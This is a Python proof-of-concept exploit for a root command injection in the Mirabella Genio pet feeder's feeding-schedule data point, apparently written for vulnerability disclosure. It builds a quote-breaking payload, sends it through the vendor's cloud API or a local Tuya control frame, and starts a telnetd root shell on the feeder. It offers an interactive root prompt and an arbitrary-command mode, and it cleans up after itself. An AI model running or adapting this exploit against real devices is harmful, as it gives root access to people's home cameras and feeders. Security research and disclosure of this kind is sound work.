#!/usr/bin/env python3
# /// script
# requires-python = ">=3.10"
# dependencies = ["tuya-mobile==1.2.0", "pycryptodome>=3.20"]
# ///
"""
Mirabella Genio Pet Feeder with Camera: data point 207 command injection (root)
Proof of concept. CVE ID pending.

The feeder's main program pastes the value of Tuya data point 207 (the feeding
schedule) into a shell command and runs it as root. A value with a single quote
in it ends the quoted text, and the rest runs as a root shell command.

Two routes reach it:
  cloud  an account email and password, through the Genio app's own cloud API
  lan    one control frame to the feeder on tcp/6668, using its local key

MODES
  list            sign in and show the feeders this account can control (changes nothing)
  check           prove it and clean up: write `id` to a marker file as root, read it back,
                  remove it, close the test shell
  shell           the same, but leave you at a root prompt on the feeder; cleans up on exit
  cmd "COMMAND"   run one command as root (50 characters at most); nothing is verified
  close           close a test shell left open by an interrupted run

EXAMPLES
  genio_feeder_dp207_rce_poc.py --email you@example.com --password 'secret' list
  genio_feeder_dp207_rce_poc.py --email you@example.com --password 'secret' check
  genio_feeder_dp207_rce_poc.py --email you@example.com --password 'secret' --route lan shell
  genio_feeder_dp207_rce_poc.py --route lan --device-ip 192.168.1.50 --device-id <id> --local-key <key> check

`check`, `shell` and `close` must be run on the same network as the feeder: the proof is read
back from the feeder itself, over a test shell the injected command opens on --shell-port.
The cloud route's request itself needs no such position.

The cloud route signs requests the way the Genio app does. The app's two signing constants are
not in this file: give them with --app-key/--app-secret or GENIO_APP_KEY/GENIO_APP_SECRET.

Use it only on a feeder and an account that are yours, or that you are authorised to test.
"""
import argparse, asyncio, dataclasses, getpass, json, os, re, socket, struct, sys, time, zlib

PRODUCT_ID = "rg9amgkvsckqla1h"      # Genio Pet Feeder with Camera
DP_SCHEDULE = 207
REQUIRED_LEN = 60                    # the handler only acts on a value exactly 60 bytes long
DEFAULT_ENDPOINT = "https://a1.tuyaeu.com/api.json"

# The Genio app's public identity. The two signing constants are supplied at run time.
APP = dict(
    name="Mirabella Genio",
    app_id="wf8s3mwvw74ernyvyuv3",
    app_secret=None,
    cert_sha256_hex="B35C91F5A2E4AB2E1182CE826A9A0739F84A8C453519CC6EE947939D1AF40F39",
    app_key=None,
    package="com.mirabella.genio",
    app_version="1.3.0",
    ttid="sdk_international@wf8s3mwvw74ernyvyuv3",
    sdk_version="6.8.0",
    device_core_version="6.8.0",
    os_system="16",
    platform="Pixel 7 Pro",
    channel="oem",
    app_rn_version="5.97",
    et=3,
    business_domain="",
    endpoints=(DEFAULT_ENDPOINT,),
)

LOG = None
SECRETS = []


def say(s=""):
    for x in SECRETS:
        if x:
            s = s.replace(x, "<hidden>")
    print(s, flush=True)
    if LOG:
        LOG.write(s + "\n"); LOG.flush()


def die(msg, code=2):
    say("[!] " + msg)
    sys.exit(code)


def make_payload(command):
    """60-byte data point value that closes the firmware's quote and runs `command`:
           A';<command>;echo '<padding>"""
    prefix, suffix = "A';", ";echo '"
    room = REQUIRED_LEN - (len(prefix) + len(suffix))
    if len(command) > room:
        die("command too long: %d characters, the most that fits is %d" % (len(command), room))
    value = prefix + command + suffix
    return value + "A" * (REQUIRED_LEN - len(value))


def port_open(host, port, timeout=3):
    try:
        socket.create_connection((host, port), timeout=timeout).close()
        return True
    except OSError:
        return False


# ---- lan route: Tuya 3.3 framing --------------------------------------------
PREFIX, SUFFIX, CONTROL = 0x000055AA, 0x0000AA55, 0x07
VER_HEADER = b"3.3" + b"\x00" * 12
UDP_KEY_SEED = b"yGAdlopoPVldABfn"   # well-known key of the Tuya discovery broadcast


def _aes():
    try:
        from Crypto.Cipher import AES
        return AES
    except ImportError:
        die("missing dependency: pip install pycryptodome (or run this file with `uv run`)")


def _pad(b):
    n = 16 - len(b) % 16
    return b + bytes([n]) * n


def _unpad(b):
    return b[:-b[-1]] if b and 1 <= b[-1] <= 16 else b


def _encrypt(plaintext, key):
    AES = _aes()
    return AES.new(key, AES.MODE_ECB).encrypt(_pad(plaintext))


def _decrypt(ciphertext, key):
    AES = _aes()
    try:
        return _unpad(AES.new(key, AES.MODE_ECB).decrypt(ciphertext))
    except Exception:
        return None


def _build_frame(command, payload, seq=1):
    header = struct.pack(">IIII", PREFIX, seq, command, len(payload) + 8)
    crc = zlib.crc32(header + payload) & 0xFFFFFFFF
    return header + payload + struct.pack(">II", crc, SUFFIX)


def lan_inject(ip, key, dev_id, command, port=6668, timeout=6.0):
    """Send the data point 207 value in one LAN control frame. Returns the device's return code."""
    value = make_payload(command)
    body = json.dumps({"devId": dev_id, "uid": dev_id, "t": str(int(time.time())),
                       "dps": {str(DP_SCHEDULE): value}}, separators=(",", ":")).encode()
    frame = _build_frame(CONTROL, VER_HEADER + _encrypt(body, key))
    s = socket.create_connection((ip, port), timeout=timeout)
    try:
        s.settimeout(timeout)
        s.sendall(frame)
        try:
            reply = s.recv(4096)
        except socket.timeout:
            reply = b""
    finally:
        s.close()
    retcode = struct.unpack(">I", reply[16:20])[0] if reply and len(reply) >= 20 else None
    return value, retcode


def find_on_lan(device_id=None, seconds=25):
    """Listen for the feeder's own discovery broadcast (UDP 6667). Sends nothing.
    Matches on the product id, so another Tuya device on the network is not mistaken for it."""
    import hashlib
    key = hashlib.md5(UDP_KEY_SEED).digest()
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEPORT, 1)
    except (AttributeError, OSError):
        pass
    s.bind(("", 6667)); s.settimeout(2)
    end = time.time() + seconds
    try:
        while time.time() < end:
            try:
                data, addr = s.recvfrom(4096)
            except socket.timeout:
                continue
            try:
                info = json.loads(_decrypt(data[20:-8], key))
            except Exception:
                continue
            if info.get("productKey") != PRODUCT_ID:
                continue
            if device_id and info.get("gwId") != device_id:
                continue
            return addr[0], info.get("gwId")
    finally:
        s.close()
    return None, None


# ---- cloud route ------------------------------------------------------------
def build_client(a, http):
    try:
        from tuya_mobile import TuyaMobileAppProfile, TuyaPasswordClient
    except ImportError:
        die("missing dependency: pip install tuya-mobile (or run this file with `uv run`)")
    if not (a.app_key and a.app_secret):
        die("the cloud route needs the Genio app's two signing constants:\n"
            "    --app-key ... --app-secret ...   or   GENIO_APP_KEY / GENIO_APP_SECRET\n"
            "    (not needed with --route lan when --device-ip, --device-id and --local-key are all given)")
    prof = dict(APP, app_key=a.app_key, app_secret=a.app_secret, endpoints=(a.endpoint,))
    fields = {f.name for f in dataclasses.fields(TuyaMobileAppProfile)}
    profile = TuyaMobileAppProfile(**{k: v for k, v in prof.items() if k in fields})
    return TuyaPasswordClient(profile, http, username=a.email or "")


async def sign_in(client, a):
    from tuya_mobile import (TuyaMobileSession, TuyaMobileAccountLocked, TuyaMobileInvalidAuth,
                             TuyaMobileInvalidCredentials, TuyaMobileMFARequired, TuyaMobileCaptchaRequired)
    if a.session_file and os.path.exists(a.session_file) and not a.fresh_login:
        d = json.load(open(a.session_file))
        client.sid, client.ecode, client.uid = str(d["sid"]), str(d["ecode"]), str(d["uid"])
        if d.get("endpoint"):
            client.mobile_url = d["endpoint"]
        client.mobile_session = TuyaMobileSession(sid=client.sid, ecode=client.ecode, uid=client.uid,
                                                  endpoint=client.mobile_url)
        try:
            await client._call("m.life.home.space.list", {})
            say("[+] signed in with the saved session (%s)" % a.session_file)
            return
        except RuntimeError as e:
            say("[*] the saved session no longer works (%s); signing in with the password" % str(e)[-40:])
    if not a.email:
        die("give --email (the account's sign-in email)")
    if a.password is None:
        a.password = os.environ.get("GENIO_PASSWORD") or getpass.getpass("Genio account password: ")
    SECRETS.append(a.password)
    say("[*] signing in (country code %s) with the email and password only ..." % a.country)
    try:
        await client.login_with_password(a.password, a.country)
    except TuyaMobileInvalidCredentials:
        die("wrong email or password. Nothing was sent to the feeder.")
    except TuyaMobileInvalidAuth:
        die("sign-in rejected. Check --country matches the account (61 Australia, 44 UK, 1 US).")
    except TuyaMobileAccountLocked:
        die("the account is locked after repeated sign-ins. Wait, or use --session-file.")
    except TuyaMobileMFARequired:
        die("this account has two-step sign-in turned on; this script cannot complete it.")
    except TuyaMobileCaptchaRequired:
        die("the service asked for a captcha (too many sign-ins). Wait, then retry.")
    say("[+] signed in: user id %s. No second step was asked for." % client.uid)
    if a.session_file:
        with open(a.session_file, "w") as fh:
            json.dump({"sid": client.sid, "ecode": client.ecode, "uid": client.uid,
                       "endpoint": client.mobile_url}, fh)
        os.chmod(a.session_file, 0o600)
        say("[+] session saved to %s" % a.session_file)


def _walk(o):
    if isinstance(o, dict):
        yield o
        for v in o.values():
            yield from _walk(v)
    elif isinstance(o, list):
        for v in o:
            yield from _walk(v)


async def account_devices(client):
    """Every device in the account's homes, as the app's own device list returns them."""
    homes = await client._call("m.life.home.space.list", {})
    gids = {o.get("gid") or o.get("groupId") for o in _walk(homes) if o.get("gid") or o.get("groupId")}
    out = {}
    for gid in gids:
        resp = await client._call("m.life.my.group.device.list", {"gid": gid}, version="2.2")
        for o in _walk(resp):
            if o.get("devId") and o.get("productId"):
                out[o["devId"]] = o
    return list(out.values())


async def cloud_publish(client, device_id, command):
    value = make_payload(command)
    say("[*] setting data point %d through the app's cloud API ..." % DP_SCHEDULE)
    say("    value (%d bytes): %r" % (len(value), value))
    try:
        res = await client.publish_dps(device_id, {str(DP_SCHEDULE): value}, device_id)
    except RuntimeError as e:
        die("the cloud refused the write: %s" % e, 1)
    say("[+] the cloud accepted it: %s" % json.dumps(res)[:200])


# ---- the test shell ---------------------------------------------------------
IAC = re.compile(rb"\xff[\xfb-\xfe].|\xff[^\xff]", re.S)


class Shell:
    """Talks to the test shell. Markers are split in the command text, so the exact marker
    only ever appears in real output, never in the echoed command line."""

    def __init__(self, ip, port):
        self.s = socket.create_connection((ip, port), timeout=20)
        self.s.settimeout(6)
        time.sleep(1.2)
        try:
            self.s.recv(4096)
        except Exception:
            pass

    def run(self, cmd, wait=2.5):
        self.s.sendall(('echo "__BE""GIN__"; %s; echo "__E""ND__"\n' % cmd).encode())
        deadline, o = time.time() + wait + 15, b""
        while time.time() < deadline:
            try:
                d = self.s.recv(32768)
                if not d:
                    break
                o += d
                if b"__END__" in o:
                    break
            except socket.timeout:
                if b"__END__" in o:
                    break
            except Exception:
                break
        txt = IAC.sub(b"", o).replace(b"\x00", b"").decode(errors="replace").replace("\r", "")
        txt = re.sub(r"\x1b\[[0-9;]*m", "", txt)
        if "__BEGIN__" in txt and "__END__" in txt:
            txt = txt.split("__BEGIN__", 1)[1].split("__END__", 1)[0]
        return "\n".join(l for l in txt.split("\n") if l.strip() and l.strip() not in ("~ #", "#")
                         and "__BE" not in l and "__E" not in l)

    def close(self):
        try:
            self.s.close()
        except Exception:
            pass


def close_test_shell(ip, port, marker=None):
    """Remove the marker, stop the listener by its process id, confirm the port is closed."""
    if not port_open(ip, port):
        say("[=] tcp/%d on %s is closed." % (port, ip))
        return True
    sh = Shell(ip, port)
    if marker:
        sh.run("rm -f /tmp/%s" % marker)
    raw = sh.run("ps | grep 'telnetd -p %d' | grep -v grep" % port, 3.0)
    for line in raw.split("\n"):
        if line.strip() and line.split()[0].isdigit():
            sh.run("kill %s" % line.split()[0], 2.0)
    sh.close()
    time.sleep(6)
    closed = not port_open(ip, port)
    say("[%s] test shell closed, feeder left as found (tcp/%d %s)"
        % ("+" if closed else "!", port, "refused" if closed else "STILL OPEN: run the `close` mode"))
    return closed


# ---- main -------------------------------------------------------------------
async def run(a):
    import aiohttp
    need_cloud = a.mode != "close" and (
        a.mode == "list" or a.route == "cloud" or not (a.device_id and a.local_key))
    async with aiohttp.ClientSession() as http:
        client, devices = None, []
        if need_cloud:
            client = build_client(a, http)
            await sign_in(client, a)
            devices = await account_devices(client)
        feeders = [d for d in devices if d.get("productId") == PRODUCT_ID]

        if a.mode == "list":
            say("\n%d device(s) in this account, %d of them this feeder model:" % (len(devices), len(feeders)))
            for d in devices:
                say("  %-24s %-32s product %s  %s  %s" % (
                    d["devId"], (d.get("name") or "")[:32], d.get("productId"),
                    "online" if d.get("isOnline", d.get("cloudOnline")) else "offline",
                    "<- feeder" if d.get("productId") == PRODUCT_ID else ""))
            say("\n[=] list: nothing was changed.")
            return 0

        # which feeder, and where it is on the network
        if not a.device_id and a.mode != "close":
            if len(feeders) == 1:
                a.device_id = feeders[0]["devId"]
            elif client:
                die("this account has %d feeders of this model; pick one with --device-id (see `list`)" % len(feeders))
        needs_ip = a.mode in ("check", "shell", "close") or a.route == "lan"
        if needs_ip and not a.device_ip:
            say("[*] listening for the feeder's own broadcast on this network (up to 25 s, sends nothing) ...")
            a.device_ip, heard = find_on_lan(a.device_id)
            if not a.device_ip:
                die("the feeder was not heard on this network. Give --device-ip, or run this on the feeder's network.")
            a.device_id = a.device_id or heard
        if not a.device_id and a.mode != "close":
            die("give --device-id")
        say("[*] feeder: device id %s%s" % (a.device_id, ", at %s" % a.device_ip if a.device_ip else ""))

        if a.mode == "close":
            return 0 if close_test_shell(a.device_ip, a.shell_port) else 1

        key = None
        if a.route == "lan":
            k = a.local_key
            if not k:
                rec = next((d for d in devices if d["devId"] == a.device_id), None)
                k = rec and rec.get("localKey")
                if not k:
                    die("the account did not return a local key for this feeder; give --local-key")
                say("[+] local key obtained from the cloud by the account (%d characters, not shown)" % len(k))
            SECRETS.append(k)
            key = k.encode() if len(k) == 16 else bytes.fromhex(k)

        async def inject(command):
            if a.route == "cloud":
                await cloud_publish(client, a.device_id, command)
            else:
                value, rc = lan_inject(a.device_ip, key, a.device_id, command)
                say("[*] sent one control frame to %s:6668" % a.device_ip)
                say("    value (%d bytes): %r" % (len(value), value))
                say("    device return code: %s (0 only means the frame was accepted, not that anything ran)" % rc)

        if a.mode == "cmd":
            await inject(a.command)
            say("[=] cmd: sent. Nothing was verified: the feeder accepts values it then ignores, and it")
            say("    ignores a value identical to the last one. Use `check` or `shell` to see a result.")
            return 0

        # check / shell
        if port_open(a.device_ip, a.shell_port):
            die("tcp/%d on the feeder is ALREADY open, so a result would prove nothing. Run the `close` mode first."
                % a.shell_port)
        say("[+] control: tcp/%d on the feeder is closed before the test" % a.shell_port)
        marker = "P" + time.strftime("%H%M%S", time.gmtime())
        await inject("id>/tmp/%s;telnetd -p %d -l /bin/sh" % (marker, a.shell_port))
        say("[*] waiting for the feeder to act ...")
        for _ in range(12):
            await asyncio.sleep(5)
            if port_open(a.device_ip, a.shell_port):
                break
        else:
            say("[!] NOT REPRODUCED: tcp/%d never opened. Is the feeder online, and did the value change?" % a.shell_port)
            return 1
        say("[+] tcp/%d is now open: the injected command ran" % a.shell_port)
        sh = Shell(a.device_ip, a.shell_port)
        ok = True
        try:
            art = sh.run("cat /tmp/%s" % marker).strip()
            own = sh.run("ls -l /tmp/%s" % marker).strip()
            ctl = sh.run("cat /tmp/%s000000 2>&1" % marker[0]).strip()
            ok = "uid=0(root)" in art and " root " in own and ("No such file" in ctl or "can't open" in ctl)
            say("    marker file contents        : %s" % art[:60])
            say("    marker file owner           : %s" % own[:70])
            say("    control, a file never written: %s" % ctl[:60])
            say("    uname -a                    : %s" % sh.run("uname -a").strip()[:100])
            say("    firmware (device's config)  : %s" % " ".join(
                sh.run("grep -i -h soft_version /etc/jffs2/*.ini 2>/dev/null | head -1").split())[:60])
            say("[%s] %s" % ("+" if ok else "!", "REPRODUCED: the command ran as root" if ok else
                             "the shell opened but the proof did not read back as expected"))
            if a.mode == "shell":
                say("\nYou are root on the feeder. One command per line; `exit` (or Ctrl-D) to leave and clean up.")
                while True:
                    try:
                        line = input("feeder# ")
                    except (EOFError, KeyboardInterrupt):
                        say("")
                        break
                    if line.strip() in ("exit", "quit"):
                        break
                    if line.strip():
                        say(sh.run(line, 4.0))
        finally:
            sh.close()
            closed = close_test_shell(a.device_ip, a.shell_port, marker)
        return 0 if (ok and closed) else 1


def main():
    global LOG
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("mode", choices=["list", "check", "shell", "cmd", "close"])
    ap.add_argument("command", nargs="?", help="for `cmd`: the command to run as root (50 characters at most)")
    g = ap.add_argument_group("account (cloud route, and to look up the feeder)")
    g.add_argument("--email", "--username", dest="email", help="the Genio account's sign-in email")
    g.add_argument("--password", help="its password. Omit to be asked, or set GENIO_PASSWORD")
    g.add_argument("--country", default="61", help="the account's country calling code (default 61, Australia)")
    g.add_argument("--app-key", default=os.environ.get("GENIO_APP_KEY"), help="Genio app signing constant (or GENIO_APP_KEY)")
    g.add_argument("--app-secret", default=os.environ.get("GENIO_APP_SECRET"), help="Genio app signing constant (or GENIO_APP_SECRET)")
    g.add_argument("--endpoint", default=DEFAULT_ENDPOINT, help="cloud region to sign in at (default: Europe, which serves Australia)")
    g.add_argument("--session-file", help="keep the sign-in here and reuse it next time, to avoid repeated sign-ins")
    g.add_argument("--fresh-login", action="store_true", help="ignore a saved session and sign in with the password")
    d = ap.add_argument_group("feeder")
    d.add_argument("--device-id", help="the feeder's device id (default: the one feeder in the account, or the one heard on the network)")
    d.add_argument("--device-ip", help="the feeder's address on this network (default: found from its own broadcast)")
    d.add_argument("--route", choices=["cloud", "lan"], default="cloud", help="how the value is delivered (default cloud)")
    d.add_argument("--local-key", help="lan route: the feeder's local key (default: asked from the cloud with the account)")
    d.add_argument("--shell-port", type=int, default=2323, help="port the test shell listens on (default 2323)")
    ap.add_argument("--log", help="also write everything printed to this file (secrets are hidden)")
    a = ap.parse_args()
    if a.mode == "cmd" and not a.command:
        ap.error("cmd needs the command, e.g.  cmd \"id>/tmp/poc207\"")
    if a.mode != "cmd" and a.command:
        ap.error("only the cmd mode takes a command")
    if a.password:
        SECRETS.append(a.password)
    if a.local_key:
        SECRETS.append(a.local_key)
    if a.log:
        LOG = open(a.log, "a")
    how = ", %s route" % a.route if a.mode in ("check", "shell", "cmd") else ""
    say("# genio_feeder_dp207_rce_poc.py %s%s   %s" % (a.mode, how, time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())))
    try:
        return asyncio.run(run(a))
    except KeyboardInterrupt:
        say("\n[!] interrupted. If a test shell was opened, run the `close` mode.")
        return 2


if __name__ == "__main__":
    sys.exit(main())
